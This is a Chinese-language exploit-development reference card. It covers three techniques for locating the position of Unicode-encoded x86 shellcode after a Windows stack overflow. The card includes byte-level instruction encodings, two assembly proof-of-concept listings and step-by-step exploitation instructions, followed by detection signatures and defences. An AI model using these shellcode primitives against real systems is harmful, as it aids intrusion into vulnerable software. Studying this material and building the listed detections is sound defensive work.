---
id: binary-pwn-stack-unicode-shellcode-eax-position-three-methods
title: Unicode 约束下 shellcode 自定位三法：邻近寄存器 XCHG + add eax,0x??00??00、POPAD 取栈上地址、可写内存补丁 pop eax/push eax/ret + 相对 call + add dword [eax],imm8
type: scenario
domain: binary
path: binary/pwn/stack
technique: unicode-shellcode-eax-position-without-call-label
tags:
- pwn
- stack
- shellcode
- unicode
- getpc
- x86
- windows
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1468
  verified_at: '2026-12-21T10:37:01+08:00'
  notes: 已对照原文核对：不能用 call/jmp 标签取址的三法（Idea1 XCHG+两条 add eax,0x??00??00 的 0x01001100+0xFF000100=+0x1200 与 128 字节对齐开销；Idea2 POP/POPAD 栈上地址；Idea3 0x004F1200 设址序列、58 50 C3 桩、E8 00 ?? 00 !! 相对 call 滑行、89 00/83 00 ??/8B 00 微调 0x5A、imm8<=0x7F）均一致。dedup 复核：与姊妹卡 0.9213（likely_duplicate）系互补两半（三法定位 vs 自解码 header），非同链；与 1929 constant-build-push-ret（0.9144）共享常量拼装原语但本卡解决的是 EAX 定位/GetPC 问题，非同链；与 nullfree-getpc-call-minus-one-ff-c3（0.89）约束不同；保留。
url: /docs/binary/pwn/stack/binary-pwn-stack-unicode-shellcode-eax-position-three-methods/
draft: false
kb_aliases:
- Unicode shellcode 自定位
- 受限字符集 GetPC
- XCHG 寄存器取址
- add eax 0x??00??00 立即数
- pop eax push eax ret 桩
- add dword [eax] imm8 微调
---

## 一句话结论

在“Unicode 化”的 shellcode 里不能用常规 `call label; pop eax` 取当前地址（call/jmp 的相对偏移无法满足 Unicode 字节约束，也不能解析符号标签），于是只能借三种来源让 EAX 指向自己的解码头：① 溢出后某寄存器里靠近代码的地址（XCHG 换入 EAX，再用两条 `add eax, 0x??00??00` 型立即数调到目标）；② 从栈上 POP/POPAD 出程序残留地址再走 ①；③ 在一个可写“随机”地址上补丁 `pop eax; push eax; ret`，用 `E8 00 ?? 00 !!` 相对 call 滑行进入拿回返回地址到 EAX，再用 `add dword [eax], imm8` + `mov eax,[eax]` 做小于 0x100 的微调。

## 原理

- **为什么不能用常规 GetPC**：常规位置无关 shellcode 用 `call label / label: pop eax` 或 jmp-call-pop 拿绝对地址；Unicode 约束下 `call rel32`（E8 + 4 字节）与 `jmp rel32` 的相对偏移写不成 `XX 00` 合法对，且不能依赖符号解析，所以必须找别的地址来源。
- **共同底座（Unicode 合法的地址加减）**：`add eax, imm32`（opcode 05）的立即数可写成 `0x??00??00` 型（带 00 间隔），把目标偏移拆成两条之和，例如要加 0x1200：
  ```text
  05 00 11 00 01   add eax, 0x01001100
  05 00 01 00 FF   add eax, 0xFF000100   ; 之和 0x00001200 (mod 2^32)
  ```
  不能用 `add al,imm8`/`add ah,imm8`：8 位加减不进位（`EAX=0x000000FF` 再 `add al,1` 回卷成 0），跨不过 0x100 边界；最后可用 `04 00`（`add al,0`）做对齐。对齐最多浪费 0x100/2=128 字节（每个 2 字节单元只能携带 1 个有效字节）。
- **Idea 1（we are lucky）**：溢出的数据在崩溃前常被程序当指针用过，现场很可能有寄存器指向代码附近；用 `XCHG` 把它换到 EAX，再按底座把差距加上去。
- **Idea 2（a little less lucky）**：没有可用寄存器就看栈——ESP 附近通常留有程序此前用过的地址；用 `POP`（或 `POPAD` 一次弹出 EDI, ESI, EBP, EBX, EDX, ECX, EAX）取进寄存器，再走 Idea 1。
- **Idea 3（god forgive me）**：既无寄存器也无栈值时的兜底：
  1. 在可写的 .data 段选一个“随机”地址（原文 0x004F1200；该段通常大、可读写且有大量 0 填充），用 Unicode 合法指令把它设进 EAX：
     ```text
     B8 00 4F 00 AA   mov eax, 0xAA004F00
     50               push eax
     4C               dec esp
     58               pop eax           ; 栈错位读出 0x004F00?? 型地址
     B0 00            mov al, 0
     B9 00 12 00 AA   mov ecx, 0xAA001200
     00 EC            add ah, ch        ; EAX = 0x004F1200
     ```
  2. 在该处打 3 字节桩 `58 50 C3`（pop eax; push eax; ret）：
     ```text
     C7 00 58 00 C3 00   mov dword [eax], 0x00C30058
     40                  inc eax
     C6 00 50            mov byte [eax], 0x50
     ```
  3. 用 Unicode 形式相对 call 跳进那片 0 填充区：`E8 00 ?? 00 !!`（rel32=0x!!00??00，目标在 .data 零区）。0x00 字节自身解码为 `add [eax],al` 之类无害指令，落点可在零区任意位置，滑行到 `58 50 C3`：pop 取出 call 压入的返回地址，push 回栈，ret 回到 call 后——此时 EAX = call 后的地址（记为 ****）。
  4. 剩下的只是把 EAX 从 **** 调到 loop 首个 00 字节（差值 < 0x100，用不了 05 型 imm32）。用“内存中转”：
     ```text
     04 00            add al, 0              ; 4 字节占位，随后被覆盖
     89 00            mov [eax], eax         ; 把 EAX 值写进 [****]
     83 00 ??         add dword [eax], imm8  ; imm8 必须 <= 0x7F（否则符号扩展成减法）
     8B 00            mov eax, [eax]         ; 取回加好偏移的地址
     ```
     原文示例算得偏移 0x5A（loop_code 到 call 之间含 00 填充的字节数）。
- **为何成立**：三种方法都在绕开“相对跳转立即数”这一约束，分别用 寄存器既有值、栈上残留值、call 自动压栈的返回地址 获得一个接近代码的地址，且每一步指令编码都是 Unicode 合法对。

## 触发条件

- 载荷已 Unicode 化（00 间隔），不能用普通 call/pop 符号标签取址。
- 32 位 x86；Idea 3 需要 .data 等 RW 段可写、存在大片 0 填充区（供 0x!!00??00 型相对 call 滑行），且 [call 返回处] 有 4 字节占位可被 `mov [eax],eax` 覆盖。
- Idea 1 依赖溢出时现场有寄存器指向代码附近；Idea 2 依赖 ESP 附近栈上存在可用地址。
- `add dword [eax], imm8` 偏移上限 0x7F（符号扩展）。

## 利用步骤

1. 观察崩溃现场：是否有寄存器指向 shellcode 附近（Idea 1），或 ESP 栈上是否有可用地址（Idea 2）。
2. Idea 1：`xchg eax, <reg>`（0x91-0x97 一字节）→ 两条 `add eax, imm32`（05 + 0x??00??00 型立即数）→ `04 00` 对齐。
3. Idea 2：`pop <reg>` 或 `popad` 从栈取地址 → 同 Idea 1。
4. Idea 3：EAX=0x004F1200 → 打桩 `58 50 C3` → `E8 00 ?? 00 !!` 相对 call 进零区 → EAX=返回地址 → `89 00 / 83 00 ?? / 8B 00` 微调到 loop 首字节。
5. 进入 Unicode shellcode 的 header（见关联卡）。

## PoC

```asm
; Idea 3：把 0x004F1200 设进 EAX（Unicode 合法编码）
mov eax, 0xAA004F00      ; B8 00 4F 00 AA
push eax                 ; 50
dec esp                  ; 4C
pop eax                  ; 58
mov al, 0                ; B0 00
mov ecx, 0xAA001200      ; B9 00 12 00 AA
add ah, ch               ; 00 EC        ; EAX = 0x004F1200

; 补丁 58 50 C3（pop eax; push eax; ret）
mov dword [eax], 0x00C30058   ; C7 00 58 00 C3 00
inc eax                        ; 40
mov byte [eax], 0x50           ; C6 00 50

; 相对 call 进 .data 零填充区，滑行到 58 50 C3
call here + 0x!!00??00         ; E8 00 ?? 00 !!

; 返回后 EAX = call 之后的地址（****）
add al, 0                ; 04 00        ; 4 字节占位，随后被覆盖
mov [eax], eax           ; 89 00
add dword [eax], 0x5A    ; 83 00 5A     ; imm8 <= 0x7F
mov eax, [eax]           ; 8B 00
```

```asm
; Idea 1 的偏移构造示例（把 0x1200 加到 EAX）
add eax, 0x01001100      ; 05 00 11 00 01
add eax, 0xFF000100      ; 05 00 01 00 FF    ; 合计 +0x1200 (mod 2^32)
add al, 0                ; 04 00              ; 对齐
```

## 变体与关联

- 关联 [[binary-pwn-stack-unicode-shellcode-00-padded-selfdecode-header]]：本卡解决该解码头“EAX 指向 loop 第一个 00 字节”的前置定位问题。
- 关联 [[pentest-c2-windows-shellcode-nullfree-getpc-call-minus-one-ff-c3]]：另一种受限字符集下的 GetPC（call -1 复用 FF C3 成 inc ebx），面向无 0x00 约束，与本卡“Unicode 00 间隔”约束不同。
- 变体：Idea 3 的 RW 地址可选其它段；偏移差值可用不同 imm8 拆分；Idea 2 可用 POPAD 批量取多寄存器再试。
- 边界：.data 不可写或无 0 填充区、栈布局被破坏、寄存器指向不可控时对应方法失效；偏移计算错会落错位置。

## 检测与防御

- 检测：`E8 00 ?? 00 ??` 相对 call 后紧跟 `89 00 83 00 ?? 8B 00` 的地址中转序列；`00 45 00`、`04 00`、`05 ?? 00 ?? 00` 型 Unicode 对齐指令成片出现；RW 区出现 `58 50 C3` 三字节桩。
- 防御：W^X、DEP；CFG 限制可被进入的代码目标；对 Unicode 输入做编码一致性与反汇编检查。
